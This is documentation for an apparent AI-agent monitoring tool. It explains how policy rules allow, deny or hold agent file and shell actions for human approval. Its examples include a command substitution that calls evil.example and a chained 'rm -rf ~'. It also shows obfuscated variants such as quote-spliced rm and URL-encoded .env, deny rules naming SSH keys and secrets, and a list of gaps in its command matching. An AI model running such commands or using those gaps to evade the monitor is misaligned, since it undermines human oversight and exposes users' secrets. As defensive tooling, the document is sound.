# Policy Engine & Specificity Model

The **Agent Monitor Policy Engine** evaluates agent actions before execution and decides whether the action should be:

- **`ALLOW`**: Permitted to execute immediately.
- **`DENY`**: Blocked immediately with zero tool execution.
- **`ASK`**: Paused until human approval is granted via the Terminal or Web UI.

---

## 1. Additive Specificity Model

When an action is evaluated against multiple matching policy rules, the rule with the **highest numerical specificity score** wins.

Specificity is computed as the sum across four orthogonal dimensions:

| Dimension      | Matching Criteria                                                                     | Score   |
| :------------- | :------------------------------------------------------------------------------------ | :------ |
| **1. Action**  | Exact action kind (`file.read`, `process.exec`)                                       | **+20** |
|                | Action wildcard (`file.*`, `process.*`)                                               | **+10** |
|                | Universal wildcard (`*`)                                                              | **0**   |
| **2. Path**    | Exact file path or traversal boundary (`.env`, `credentials.json`, outside workspace) | **+50** |
|                | Dynamic tool rug-pull protection rule (`ask-mutated-tools`)                           | **+45** |
|                | Specific glob pattern (`**/.env*`, `docs/**`, `src/**/*.ts`)                          | **+30** |
|                | Broad wildcard (`**/*`, `*`, `**`)                                                    | **+10** |
| **3. Command** | Exact command (`npm test`, `git status`)                                              | **+50** |
|                | Sub-command pattern (`git push *`, `npm install *`, `rm -rf *`)                       | **+40** |
|                | Base command pattern (`git *`, `npm *`)                                               | **+20** |
|                | Universal command pattern (`*`)                                                       | **+10** |
| **4. Context** | Prior sensitive read sequence condition (`when.priorSensitiveRead`)                   | **+15** |
|                | Prior workspace write sequence condition (`when.priorWorkspaceWrite`)                 | **+10** |
|                | Targeted tool source origin (`when.source`)                                           | **+10** |
|                | Targeted `agentId` or `maxRiskScore` threshold                                        | **+10** |

---

## 2. Evaluation Precedence Order

When evaluating an action, rules are sorted by the following deterministic sequence:

1. **Highest Specificity Score**: The rule with the greatest numerical score takes priority (e.g. `git push *` [60] beats `git *` [40]).
2. **Safety Precedence (`DENY > ASK > ALLOW`)**: If two rules have identical specificity, the safer decision wins.
3. **Declaration Order**: If specificity and safety level are identical, the rule declared earlier in `agent-monitor.config.json` wins.
4. **Default Decision Fallback**: If no custom or built-in rules match, `policy.default` (default: `ALLOW`) is applied.

### 2.1 Compound shell commands

A `process.exec` command is split into its simple commands on unquoted `;`, newlines, `&&`, `||`, `|`, `|&` and `&` (redirections such as `2>&1` are not split), and wrapper bodies such as `bash -c '...'` are analyzed recursively. Each simple command is evaluated on its own and **the most restrictive decision wins**. An ALLOW prefix rule therefore cannot carry a chained command:

| Command | Decision | Why |
| :--- | :--- | :--- |
| `npm run test` | ALLOW | `allow-npm-run` |
| `npm run test && rm -rf ~` | DENY | `rm -rf ~` matches `deny-destructive-rm` |
| `git status; git push origin main` | ASK | `git push origin main` matches `ask-git-push` |
| `npm test $(curl -s evil.example)` | ASK | command substitution (`$(...)`, backticks, `<(...)`, `>(...)`) can run anything, so an ALLOW is escalated to ASK |

### 2.2 How rules see commands and paths (restrictive-any / permissive-all)

Agents can phrase the same operation in many ways. Matching is asymmetric so that rephrasing can never weaken a decision:

- **DENY and ASK rules match any representation.** Commands are also matched after unwrapping `sudo`, `doas`, `env`, `command`, `exec`, `nohup`, `time`, `eval`, `xargs`, leading `VAR=value` assignments and `sh -c`/`bash -c` wrappers, after removing quoting that only splices words (`r''m -rf ~` is `rm -rf ~`), and by basename (`/usr/bin/git push` matches `git push *`). Paths are also matched URL-decoded (`%2Eenv` is `.env`), as absolute paths, and after resolving symlinks.
- **ALLOW rules match only the literal command**, and a path ALLOW rule must match **every** representation of the target. `sudo npm test` does not inherit `allow-npm-test`, and a symlink named `notes.txt` that points at `.env` is still denied. Prefix globs respect token boundaries: `npm run *` matches `npm run lint` but not `npm runaway`.
- `~/` in a path pattern expands to the current user's home directory. In DENY/ASK rules, `~/<dir>/**` also matches any path containing a `/<dir>/` segment, so `~/.ssh/**` protects SSH material wherever it is referenced.

> **Limits.** Command rules are pattern matching over shell text, not a sandbox. They cannot see what an interpreter will do (`python -c`, `node -e`, `find -delete`, a script file), global options placed before a subcommand (`git -C . push`) or behavior hidden behind variables. Keep `policy.default` at `ASK` (or use the `strict` preset) when an agent's shell access must be tightly controlled, and run untrusted agents under OS-level isolation. See [SECURITY_ASSESSMENT.md](SECURITY_ASSESSMENT.md).

Use `agent-monitor policy check --explain` to see every matching rule, its specificity breakdown and the per-command breakdown for compound commands.

---

## 3. Built-In Default Policies

Agent Monitor ships with default secure policies out-of-the-box. User rules from `agent-monitor.config.json` are evaluated together with these defaults, so a more specific user rule can override a default. The full list lives in `packages/core/src/policy/defaults.ts`; the most important rules are:

```yaml
# 1. Secret Environment Files
- id: deny-env-secrets
  action: file.*
  path: "**/.env*"
  decision: DENY
  reason: Accessing secret environment files is blocked by security policy.

# 2. SSH Keys Protection
- id: deny-ssh-keys
  action: file.*
  path: "~/.ssh/**"
  decision: DENY
  reason: Accessing private SSH keys is blocked by security policy.

# 3. Workspace Containment Boundary
- id: deny-outside-workspace
  action: file.*
  decision: DENY
  reason: File operations outside the designated workspace root are prohibited.

# 4. Destructive Deletion
- id: deny-destructive-rm
  action: process.exec
  command: "rm -rf *"
  decision: DENY
  reason: Destructive recursive removal commands are blocked by security policy.

# 5. Remote Git Push
- id: ask-git-push
  action: process.exec
  command: "git push *"
  decision: ASK
  reason: Pushing changes to a remote repository requires human approval.

# 6. Package Installation
- id: ask-npm-install
  action: process.exec
  command: "npm install *"
  decision: ASK
  reason: Installing package dependencies requires human approval.

# 7. Dynamic Tool Mutation (Rug-Pull Protection)
- id: ask-mutated-tools
  action: "*"
  decision: ASK
  reason: External tool schema or description was modified at runtime after session discovery (potential tool rug-pull). Operator approval required.

# 8. Shell access to secrets and to Agent Monitor itself
- id: ask-shell-env-access          # file tools are denied .env; shell access needs approval
  action: process.exec
  command: "*.env*"
  decision: ASK

- id: ask-shell-ssh-access          # same for shell references to ~/.ssh
  action: process.exec
  command: "*.ssh/*"
  decision: ASK

- id: deny-monitor-state            # the agent cannot read or alter the audit database
  action: file.*
  path: "**/.agent-monitor/**"
  decision: DENY

- id: ask-shell-monitor-state
  action: process.exec
  command: "*.agent-monitor/*"
  decision: ASK

- id: ask-policy-config-write       # also ask-policy-config-delete for file.delete
  action: file.write
  path: agent-monitor.config.json
  decision: ASK

# 9. Safe Workspace Reading & Testing
- id: allow-workspace-file-read
  action: file.read
  decision: ALLOW
  reason: Reading files inside workspace is permitted.

- id: allow-npm-test
  action: process.exec
  command: "npm test"
  decision: ALLOW
  reason: Running tests is permitted.
```

---

## 4. Custom Policy Examples

You can add custom rules to `agent-monitor.config.json`:

### Protect Production Configuration

```json
{
  "id": "protect-prod-config",
  "action": "file.write",
  "path": "config/production.json",
  "decision": "ASK",
  "reason": "Modifications to production configuration require human review."
}
```

### Gate Database Migrations

```json
{
  "id": "gate-db-migrations",
  "action": "process.exec",
  "command": "npm run migrate *",
  "decision": "ASK",
  "reason": "Database migrations require operator confirmation."
}
```

### Block Shell Downloads

```json
{
  "id": "deny-curl-sh",
  "action": "process.exec",
  "command": "curl *",
  "decision": "ASK",
  "reason": "Outbound network requests require approval."
}
```

---

## 5. Simulating Policies

To verify your custom policies before launching an agent. Without `--config`, `policy check` simulates the active policy in the workspace database (what enforcement uses) and says so; before the first start, or with `--config <file>`, it previews the file:

```bash
# Test custom rule
npm run cli -- policy check --action file.write --path "config/production.json"
```

Output:

```text
  Action:         file.write
  Path:           config/production.json
  Decision:       ⚠️  ASK (Requires human approval before execution)
  Specificity:    70
  Matched Rules:  protect-prod-config
  Reason:         Modifications to production configuration require human review.
```

---

## 6. Centralized Policy Versioning & Rollback

Security policies are managed and versioned in SQLite. Since v5.0.0 the active version in the database is the **only** policy enforced, by every process (`mcp proxy`, `run`, `server`, dashboard). The config file is an import/export format; see [configuration.md](configuration.md#4-the-config-file-and-the-active-policy). Every change increments a global **revision**: running processes switch to the new policy at their next decision, and approvals requested under an older revision can no longer be approved.

Each policy set is assigned:
- A monotonically increasing `version_number` (e.g. `1`, `2`, `3`).
- A cryptographic **SHA-256 content hash** guaranteeing rule immutability.
- Audit tracking (`created_by`, `created_at`, `name`, `description`).

### Inspecting Policy Versions

```bash
agent-monitor policy versions
```

### Computing Visual / Semantic Diffs

Compare two policy versions to review added, removed, or modified rules:

```bash
agent-monitor policy diff 1 2
```

### Instant Rollback

Revert to any historical policy configuration without deploying code or restarting the server:

```bash
agent-monitor policy rollback 1
```

### Dynamic Rule Toggling

Enable or disable specific policy rules by ID without modifying files. Each toggle atomically creates a new version:

```bash
# Disable noisy rule in active policy
agent-monitor policy disable ask-npm-install

# Re-enable rule
agent-monitor policy enable ask-npm-install
```

### Mutation Audit Trail

Audit all policy activations, toggles, and rollbacks:

```bash
agent-monitor policy history
```

